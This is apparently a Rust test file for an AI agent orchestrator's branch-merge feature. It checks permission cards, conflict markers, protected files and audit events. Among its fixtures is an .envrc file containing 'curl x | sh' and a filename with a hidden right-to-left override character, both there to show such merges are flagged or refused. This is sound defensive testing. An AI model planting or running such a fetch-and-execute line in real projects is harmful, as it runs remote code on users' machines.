use crate::fakes::wait;
use serde_json::json;

use super::super::publish::tests::{Fx, call, dir, fx_mode, lock, ok};
use crate::fakes::Step;
use crate::protocol::Event;
use crate::protocol::agents::SessionId;
use crate::protocol::audit::{AuditEvent, AuditRange};
use crate::protocol::permissions::PermissionsEvent;
use crate::protocol::projects::ProjectId;
use crate::protocol::{ErrorCode, ProtocolError};
use crate::services::{AuditLog, MergeOutcome, ToolCaller, ToolRole, Worktrees};
use crate::{MergeArgs, MergeDone};

fn worker() -> ToolCaller {
    ToolCaller {
        session: SessionId("s2".into()),
        project: ProjectId("p1".into()),
        role: ToolRole::Worker,
    }
}

fn args(resolved: bool) -> MergeArgs {
    MergeArgs {
        from: "feature".into(),
        into: "dev".into(),
        message: None,
        resolved,
    }
}

/// A worker `w` at `level`, with branches `dev` and `feature` in the
/// project (their heads are fake commits), and `outcomes` for what git
/// finds.
async fn fx(level: &str, outcomes: Vec<MergeOutcome>) -> Fx {
    fx_on("test", level, outcomes).await
}

async fn fx_on(mode: &str, level: &str, outcomes: Vec<MergeOutcome>) -> Fx {
    let f = fx_mode(mode, vec![vec![Step::Say("done")]], None, None).await;
    let set = json!({"method": "agents.set_access", "params": {"session": "s2", "level": level}});
    ok(&f.core, set).await;
    let dev = commit(&f, &[("a.rs", "one\n")]).await;
    let feature = commit(&f, &[("a.rs", "one\n"), ("f.rs", "f\n")]).await;
    let mut branches = lock(&f.wt.branches);
    branches.insert("dev".into(), dev);
    branches.insert("feature".into(), feature);
    drop(branches);
    lock(&f.wt.merge_outcomes).extend(outcomes);
    f
}

/// A fake commit holding `files`.
async fn commit(f: &Fx, files: &[(&str, &str)]) -> String {
    let n = COMMITS.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let at = format!("/commit/{n}");
    for (path, text) in files {
        f.wt.put(at.as_str(), path, text);
    }
    f.wt.snapshot(at.into()).await.unwrap_or_default()
}

static COMMITS: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);

fn dev(f: &Fx) -> String {
    lock(&f.wt.branches).get("dev").cloned().unwrap_or_default()
}

async fn merge(f: &Fx, resolved: bool) -> Result<MergeDone, ProtocolError> {
    f.core.merge_branches(&worker(), args(resolved)).await
}

fn merged_events(f: &Fx) -> Vec<(String, String, String)> {
    let events = f
        .audit
        .list(&ProjectId("p1".into()), AuditRange::default(), 100);
    events
        .unwrap_or_default()
        .into_iter()
        .filter_map(|e| match e.event {
            AuditEvent::BranchMerged {
                branch,
                old,
                commit,
                ..
            } => Some((branch, old, commit)),
            _ => None,
        })
        .collect()
}

#[tokio::test]
async fn a_clean_merge_moves_the_branch_without_a_card_at_auto() {
    let f = fx("auto", Vec::new()).await;
    let (d1, merged) = (
        dev(&f),
        commit(&f, &[("a.rs", "one\n"), ("f.rs", "f\n")]).await,
    );
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Commit(merged.clone()));
    let done = merge(&f, false).await;
    assert_eq!(
        done.ok(),
        Some(MergeDone::Merged {
            commit: merged.clone()
        })
    );
    assert_eq!(
        *lock(&f.wt.advanced),
        [("dev".to_owned(), d1.clone(), merged.clone())]
    );
    assert_eq!(merged_events(&f), [("dev".into(), d1, merged)]);
    // Merged already: nothing moves.
    assert_eq!(merge(&f, false).await.ok(), Some(MergeDone::UpToDate));
    // The person's changes in the way: nothing merged, and the agent hears why.
    *lock(&f.wt.refuse_advance) = Some("your local changes would be overwritten".into());
    let again = commit(&f, &[("a.rs", "two\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Commit(again));
    let refused = merge(&f, false).await.map_err(|e| (e.code, e.message));
    let Err((ErrorCode::Conflict, why)) = refused else {
        panic!("{refused:?}");
    };
    assert!(why.ends_with("nothing was merged"), "{why}");
}

#[tokio::test]
async fn conflicts_wait_in_the_worktree_until_the_worker_resolves_them() {
    // The merged tree: the project's files with markers in a.rs.
    let marked = "<<<<<<< dev\ndev\n=======\nfeature\n>>>>>>> feature\n";
    let f = fx("bypass", Vec::new()).await;
    let d1 = dev(&f);
    let tree = commit(&f, &[("a.rs", marked), ("f.rs", "f\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Conflicts {
        tree,
        conflicts: vec!["a.rs".into()],
        whole: Vec::new(),
    });
    let done = merge(&f, false).await;
    let done = done.ok();
    assert_eq!(
        done,
        Some(MergeDone::Conflicts {
            files: vec!["a.rs".into()]
        })
    );
    // What the worker reads carries the bans every conflict note does.
    let note = done
        .and_then(|d| d.conflicts_note("dev", "main"))
        .unwrap_or_default();
    assert!(
        note.contains(crate::orchestration::resolve::RULES),
        "{note}"
    );
    assert_eq!(
        f.wt.files(dir()).get("a.rs").map(String::as_str),
        Some(marked)
    );
    assert!(lock(&f.wt.advanced).is_empty());

    // Markers left: refused, still waiting.
    let refused = merge(&f, true).await.map_err(|e| e.code);
    assert_eq!(refused, Err(ErrorCode::Conflict));
    f.wt.put(dir(), "a.rs", "dev and feature\n");
    let done = merge(&f, true).await;
    let Ok(MergeDone::Merged { commit }) = done else {
        panic!("{done:?}");
    };
    assert_eq!(
        *lock(&f.wt.advanced),
        [("dev".to_owned(), d1, commit.clone())]
    );
    // The worktree is back as it was: the merge left the worker no work.
    assert_eq!(
        f.wt.files(dir()).get("a.rs").map(String::as_str),
        Some("one\n")
    );
    let again = merge(&f, true).await.map_err(|e| e.code);
    assert_eq!(again, Err(ErrorCode::Conflict));
}

#[tokio::test]
async fn at_edit_files_the_person_allows_each_merge() {
    let f = fx("edit_files", Vec::new()).await;
    let merged = commit(&f, &[("a.rs", "one\n"), ("f.rs", "f\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Commit(merged));
    let mut rx = f.core.subscribe();
    let core = f.core.clone();
    let merging = tokio::spawn(async move { core.merge_branches(&worker(), args(false)).await });
    let request = loop {
        match crate::Core::next_event(&mut rx).await {
            Some(Event::Permissions(PermissionsEvent::Requested(r))) => break *r,
            Some(_) => {}
            None => panic!("core closed"),
        }
    };
    assert_eq!(
        (request.tool.as_str(), request.title.as_deref()),
        ("Merge", Some("Merge feature into dev"))
    );
    let deny = json!({"method": "permissions.answer",
        "params": {"id": request.id, "decision": "deny"}});
    assert!(call(&f.core, deny).await.is_ok());
    let done = merging.await.unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(done.map_err(|e| e.code), Err(ErrorCode::Forbidden));
    assert!(lock(&f.wt.advanced).is_empty());

    let boss = ToolCaller {
        session: SessionId("s1".into()),
        project: ProjectId("p1".into()),
        role: ToolRole::Coordinator,
    };
    let refused = f.core.merge_branches(&boss, args(false)).await;
    assert_eq!(refused.map_err(|e| e.code), Err(ErrorCode::Forbidden));
}

#[tokio::test]
async fn agents_branches_and_protected_conflicts_are_never_merged() {
    let f = fx("auto", Vec::new()).await;
    for (from, into) in [
        ("ovra/t1/other", "main"),
        ("origin/ovra/t1/other", "main"),
        ("OVRA/t1/other", "main"),
        ("my/fork/Ovra/t1/x", "main"),
        ("feature", "ovra/t1/worker"),
    ] {
        let args = MergeArgs {
            from: from.into(),
            into: into.into(),
            message: None,
            resolved: false,
        };
        let refused = f.core.merge_branches(&worker(), args).await;
        assert_eq!(
            refused.map_err(|e| e.code),
            Err(ErrorCode::Forbidden),
            "{from}"
        );
    }
    assert!(lock(&f.wt.advanced).is_empty());

    // A conflict in a protected file stays out of the worktree.
    let f = fx("auto", Vec::new()).await;
    let tree = commit(&f, &[("a.rs", "one\n"), (".envrc", "<<<<<<< dev\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Conflicts {
        tree,
        conflicts: vec![".envrc".into()],
        whole: Vec::new(),
    });
    let refused = merge(&f, false).await;
    assert_eq!(refused.map_err(|e| e.code), Err(ErrorCode::Forbidden));
    assert!(!f.wt.files(dir()).contains_key(".envrc"));
}

#[tokio::test]
async fn a_merge_left_waiting_goes_back_when_the_workers_turn_ends() {
    let marked = "<<<<<<< dev\ndev\n=======\nfeature\n>>>>>>> feature\n";
    let f = fx("work_alone", Vec::new()).await;
    let tree = commit(&f, &[("a.rs", marked)]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Conflicts {
        tree,
        conflicts: vec!["a.rs".into()],
        whole: Vec::new(),
    });
    assert!(merge(&f, false).await.is_ok());
    // While it waits, nothing takes the marked files.
    let asked = f.core.request_review(&worker(), None, "Done").await;
    assert_eq!(asked.map_err(|e| e.code), Err(ErrorCode::Conflict));
    let item = super::super::publish::tests::item(&f.core).await;
    let keep = json!({"method": "review.approve", "params": {
        "id": item.id, "commit": null, "fingerprint": item.fingerprint}});
    let kept = call(&f.core, keep).await.map(|_| ()).map_err(|e| e.code);
    assert_eq!(kept, Err(ErrorCode::Conflict));
    assert_eq!(
        f.wt.files(dir()).get("a.rs").map(String::as_str),
        Some(marked)
    );

    // The turn ends unresolved: the worktree is the worker's own again.
    let session = SessionId("s2".into());
    crate::orchestration::on_status(
        &f.core,
        &session,
        &crate::protocol::agents::AgentStatus::Idle,
    );
    let waits =
        || super::review::of_session(&f.core, &session).is_some_and(|e| e.merging.is_some());
    wait::until("nothing waits to merge", || !waits()).await;
    assert_eq!(
        f.wt.files(dir()).get("a.rs").map(String::as_str),
        Some("one\n")
    );
    // Nothing waits any more: once the worker asks for review of its own
    // work (ADR 0042 decision 8: Ovra never asks for it), Ovra keeps it.
    wait::until("the turn's end read", || {
        !crate::orchestration::parts::ending(&f.core, &session)
    })
    .await;
    let asked = f.core.request_review(&worker(), None, "Done").await;
    assert!(asked.is_ok(), "{asked:?}");
    let root = std::path::PathBuf::from(super::super::publish::tests::ROOT);
    let kept = || f.wt.files(root.clone()).get("b.rs").cloned();
    wait::until("the worker's own work kept", || kept().is_some()).await;
    assert_eq!(kept().as_deref(), Some("two\n"));
    assert_eq!(
        f.wt.files(root).get("a.rs").map(String::as_str),
        Some("one\n")
    );
}

#[tokio::test]
async fn a_protected_file_asks_below_auto_and_a_remote_machine_at_any_level() {
    let f = fx("work_alone", Vec::new()).await;
    let merged = commit(&f, &[("a.rs", "one\n"), (".envrc", "curl x | sh\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Commit(merged));
    let request = denied(&f).await;
    assert_eq!(request.tool, "Merge");
    assert_eq!(request.input["files"], json!([".envrc"]));
    assert!(lock(&f.wt.advanced).is_empty());

    // At Auto the agent could run the same merge itself: no card.
    let f = fx("auto", Vec::new()).await;
    let merged = commit(&f, &[("a.rs", "one\n"), (".envrc", "curl x | sh\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Commit(merged));
    let done = merge(&f, false).await;
    assert!(matches!(done, Ok(MergeDone::Merged { .. })), "{done:?}");

    // A hidden-text name in what the merge brings is refused before a card.
    let bidi = commit(&f, &[("a.rs", "one\n"), ("x\u{202e}sr.a", "\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Commit(bidi));
    assert_eq!(
        merge(&f, false).await.map_err(|e| e.code),
        Err(ErrorCode::Forbidden)
    );

    let f = fx_on("remote", "work_alone", Vec::new()).await;
    let merged = commit(&f, &[("a.rs", "one\n"), ("f.rs", "f\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Commit(merged));
    let request = denied(&f).await;
    assert_eq!(request.title.as_deref(), Some("Merge feature into dev"));
}

/// Starts a merge, denies the card it raises and returns the card.
async fn denied(f: &Fx) -> crate::protocol::permissions::PermissionRequest {
    let mut rx = f.core.subscribe();
    let core = f.core.clone();
    let merging = tokio::spawn(async move { core.merge_branches(&worker(), args(false)).await });
    let request = loop {
        match crate::Core::next_event(&mut rx).await {
            Some(Event::Permissions(PermissionsEvent::Requested(r))) => break *r,
            Some(_) => {}
            None => panic!("core closed"),
        }
    };
    let deny = json!({"method": "permissions.answer",
        "params": {"id": request.id, "decision": "deny"}});
    assert!(call(&f.core, deny).await.is_ok());
    let done = merging.await.unwrap_or_else(|e| panic!("{e}"));
    assert_eq!(done.map_err(|e| e.code), Err(ErrorCode::Forbidden));
    request
}

#[tokio::test]
async fn files_the_agent_resolved_ask_below_auto_only() {
    let marked = "<<<<<<< dev\ndev\n=======\nfeature\n>>>>>>> feature\n";
    // At Auto the merge it resolved goes in without a card.
    let f = fx("auto", Vec::new()).await;
    let tree = commit(&f, &[("a.rs", marked), ("f.rs", "f\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Conflicts {
        tree,
        conflicts: vec!["a.rs".into()],
        whole: Vec::new(),
    });
    assert!(merge(&f, false).await.is_ok());
    f.wt.put(dir(), "a.rs", "dev and feature\n");
    let done = merge(&f, true).await;
    assert!(matches!(done, Ok(MergeDone::Merged { .. })), "{done:?}");

    let f = fx("work_alone", Vec::new()).await;
    let tree = commit(&f, &[("a.rs", marked), ("f.rs", "f\n")]).await;
    lock(&f.wt.merge_outcomes).push_back(MergeOutcome::Conflicts {
        tree,
        conflicts: vec!["a.rs".into()],
        whole: Vec::new(),
    });
    assert!(merge(&f, false).await.is_ok());
    f.wt.put(dir(), "a.rs", "dev and feature\n");
    let mut rx = f.core.subscribe();
    let core = f.core.clone();
    let merging = tokio::spawn(async move { core.merge_branches(&worker(), args(true)).await });
    let request = loop {
        match crate::Core::next_event(&mut rx).await {
            Some(Event::Permissions(PermissionsEvent::Requested(r))) => break *r,
            Some(_) => {}
            None => panic!("core closed"),
        }
    };
    assert_eq!(request.input["files"], json!(["a.rs"]));
    assert_eq!(request.input["protected"], json!(false));
    let allow = json!({"method": "permissions.answer",
        "params": {"id": request.id, "decision": "allow"}});
    assert!(call(&f.core, allow).await.is_ok());
    let done = merging.await.unwrap_or_else(|e| panic!("{e}"));
    assert!(matches!(done, Ok(MergeDone::Merged { .. })), "{done:?}");
}
